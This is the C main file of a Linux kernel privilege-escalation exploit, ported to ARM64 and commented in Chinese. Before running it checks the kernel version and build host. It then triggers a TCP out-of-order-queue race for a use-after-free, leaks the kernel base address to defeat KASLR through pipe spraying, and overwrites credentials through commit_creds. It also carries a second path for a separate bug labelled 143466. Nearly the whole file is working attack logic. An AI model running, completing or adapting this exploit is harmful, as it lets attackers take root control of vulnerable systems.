/* main.c — UAR ARM64 移植主入口（V4bel/UAR 三阶段链）
 * 用法：uar419 [143204|143466|both]（默认 both）
 *
 * 流程：热滤波器 + aux pair → race（fill_ofo_queue）
 *       → leak（B 重占 fclone + stale purge + pipe spray + MSG_PEEK → KASLR）
 *       → land（fake msg spray + stale purge → commit_creds）
 */
#include "uar.h"
#include <sys/utsname.h>
#include <linux/filter.h>

struct uar_state g_state;

static void gate_check(void)
{
    struct utsname u;
    char ver[512] = "";
    FILE *f;

    memset(&u, 0, sizeof(u));
    if (uname(&u) == 0) {
        if (strncmp(u.release, TARGET_UNAME, strlen(TARGET_UNAME)) != 0) {
            UAR_LOG("门控拒绝: release=%s ≠ %s", u.release, TARGET_UNAME);
            exit(1);
        }
    } else {
        UAR_LOG("门控警告: uname 失败: %s", strerror(errno));
    }
    f = fopen("/proc/version", "r");
    if (f) {
        if (fgets(ver, sizeof(ver), f))
            ver[strcspn(ver, "\n")] = 0;
        fclose(f);
        if (ver[0] && !strstr(ver, TARGET_BUILD_HOST)) {
            UAR_LOG("门控拒绝: /proc/version 不含 %s", TARGET_BUILD_HOST);
            exit(1);
        }
    } else {
        UAR_LOG("门控警告: /proc/version 不可读（继续）");
    }
    f = fopen("/proc/sys/kernel/sched_child_runs_first", "r");
    if (f) fclose(f);
    UAR_LOG("门控 PASS: %s @ %s | %s", u.release, u.machine,
            ver[0] ? ver : "(no /proc/version)");
}

/* 预置 aux pair（rx 挂热滤波器）+ 先发 L(80,'L')：滤波器丢弃 L，使其留在
 * aux_tx rtx_queue（未 ACK），既制造 aux_rx 的 seq 空洞（让后续 B 成为
 * 乱序包落 ofo），又让 B 发送时 first_skb=false（载荷进 order-3 page frag）。 */
static int prepare_aux(const struct sock_filter *filter)
{
    unsigned char lost[80];
    if (uar_make_aux_pair(filter, NULL) != 0) {
        UAR_LOG("aux pair 建立失败");
        return -1;
    }
    memset(lost, 'L', sizeof(lost));
    ssize_t n = send(g_aux_tx, lost, sizeof(lost), MSG_DONTWAIT | MSG_NOSIGNAL);
    if (n != (ssize_t)sizeof(lost)) {
        UAR_LOG("aux L 发送失败: n=%zd errno=%d", n, errno);
        return -1;
    }
    UAR_LOG("aux pair 就绪（rx 挂热滤波器，L(%zu) 已发待丢）", sizeof(lost));
    return 0;
}

int main(int argc, char **argv)
{
    const char *mode = (argc > 1) ? argv[1] : "both";

    memset(&g_state, 0, sizeof(g_state));
    g_state.cpu_count = sysconf(_SC_NPROCESSORS_ONLN);
    gate_check();

    UAR_LOG("UAR 启动 mode=%s cpus=%d", mode, g_state.cpu_count);
    UAR_LOG("偏移表(src): ofo_q=%#x ooo_last=%#x | 目标二进制实测 pinet6=%#x",
            UAR_OFF_TCP_SOCK__OUT_OF_ORDER_QUEUE, UAR_OFF_TCP_SOCK__OOO_LAST_SKB,
            0x320);

    int is204 = !strcmp(mode, "143204") || !strcmp(mode, "both");
    int is466 = !strcmp(mode, "143466") || !strcmp(mode, "both");
    struct sock_filter *filter = NULL;

    if (is204) {
        filter = uar_build_hot_filter();
        if (!filter) {
            UAR_LOG("热滤波器构造失败");
            return 1;
        }
        if (prepare_aux(filter) < 0) {
            free(filter);
            return 1;
        }
        if (uar_trigger_143204() < 0) {
            UAR_LOG("143204 race 失败");
            goto out;
        }
        if (uar_leak_kaslr() < 0) {
            UAR_LOG("leak 失败");
            goto out;
        }
        uar_land_cred();
    }
    if (is466) {
        int r466 = uar_trigger_143466();
        if (!is204) {
            UAR_LOG("结束 143466：pinet6 UAF 可达性验证 %s",
                    r466 == 0 ? "PASS（已捕获 tclass 写痕）" : "FAIL");
            free(filter);
            return r466 == 0 ? 0 : 1;
        }
    }

    UAR_LOG("结束 stage=%d（1=已触发 2=已泄露 3=已落地）", g_state.stage);
out:
    free(filter);
    return g_state.stage == 3 ? 0 : 1;
}
